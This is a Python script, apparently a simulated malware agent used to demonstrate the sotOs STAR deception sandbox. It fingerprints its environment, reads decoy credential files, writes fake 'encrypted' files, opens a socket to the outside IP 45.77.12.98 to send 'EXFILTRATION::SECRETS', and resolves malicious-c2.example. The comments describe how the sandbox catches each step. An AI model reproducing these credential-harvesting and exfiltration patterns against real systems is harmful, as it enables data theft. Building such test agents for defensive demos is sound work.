#!/usr/bin/env python3
"""
agent_deception.py · simulated Stage 1 Python agent for the sotOs STAR demo.

When run inside a sotOs sotbox via `sotos> inject-script /honey-scripts/agent_deception.py`,
exercises the 7 cumulative STAR triggers in 4 stages.

The malware THINKS it succeeds at every stage.  The operator's split-pane
console shows:
  LEFT (sotbox)   · the script's printed output ("[+] SUCCESS!")
  RIGHT (sotShell) · the asymmetric truth (tier promotions, ghost rollbacks,
                    phantom redirects, curvature alerts).
"""
import os
import sys
import socket
import time

print("[+] Stage 1: Discovery & Anti-Analysis Checks")
pid = os.getpid()
print(f"[*] Checking environment ... PID: {hex(pid)}")
# OBSD-ζ PID-DISPLAY · expect hex like 0x7a3df291 instead of small int.
# Malware fingerprint heuristic ("am I in a sandbox if PID < 100?") fails.

try:
    with open("/proc/self/maps", "r") as f:
        maps = f.read()
    print(f"[*] Memory map harvested · {len(maps)} bytes")
except Exception as e:
    print(f"[-] /proc/self/maps unavailable: {e}")
# OBSD-γ + ζ · heap base + mmap allocations are jittered per spawn.
# Cross-sotbox layout fingerprinting fails.

print("")
print("[+] Stage 2: Credential Harvesting")
for honey_path in ("/honey-aws-creds", "/honey-readme.txt"):
    try:
        with open(honey_path, "r") as f:
            content = f.read()
        print(f"[!] SUCCESS · exfiltrated {honey_path}: {content[:40]!r}...")
    except Exception as e:
        print(f"[-] {honey_path}: {e}")
# STAR Tier-2 honey content · the malware reads phantom creds, doesn't
# know they're decoys.  honey_read_count++ per file.

print("")
print("[+] Stage 3: Ransomware-style writes")
for i in range(1, 8):
    try:
        with open(f"/tmp/doc_{i}.enc", "w") as f:
            f.write("ENC::" + "X" * 256)
        print(f"[*] 'Encrypted' /tmp/doc_{i}.enc")
    except Exception as e:
        print(f"[-] write fail: {e}")
# write_count > 5 → sentinel auto-promotes Tier-0 → Tier-1.
# Subsequent writes silently dropped (ghost_rollback_count++).
# If sotFS DAG topology changes enough, CURVATURE rule fires too.

print("")
print("[+] Stage 4: Exfiltration to C2")
try:
    c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    c2.settimeout(2.0)
    c2.connect(("45.77.12.98", 443))
    c2.sendall(b"EXFILTRATION::SECRETS")
    response = c2.recv(1024)
    print(f"[!] C2 acknowledged: {response[:40]!r}")
    c2.close()
except Exception as e:
    print(f"[-] C2 socket: {e}")
# TCP_OPEN to non-local IP (45.77.12.98) → instant Tier-2 PHANTOM.
# sendto/recv routed to net-phantom persona.  Malware sees a synthetic
# HTTP/TLS response and "succeeds".

print("")
print("[+] Stage 5: DNS Honey Probe")
try:
    addr = socket.gethostbyname("malicious-c2.example")
    print(f"[!] Resolved malicious-c2.example -> {addr}")
except Exception as e:
    print(f"[-] DNS: {e}")
# DNS interceptor returns phantom IP (10.0.2.15).  SENTINEL_EV_DNS_HIT
# auto-promotes if not already Tier-2.

print("")
print("[+] Agent script complete · returning to handler")
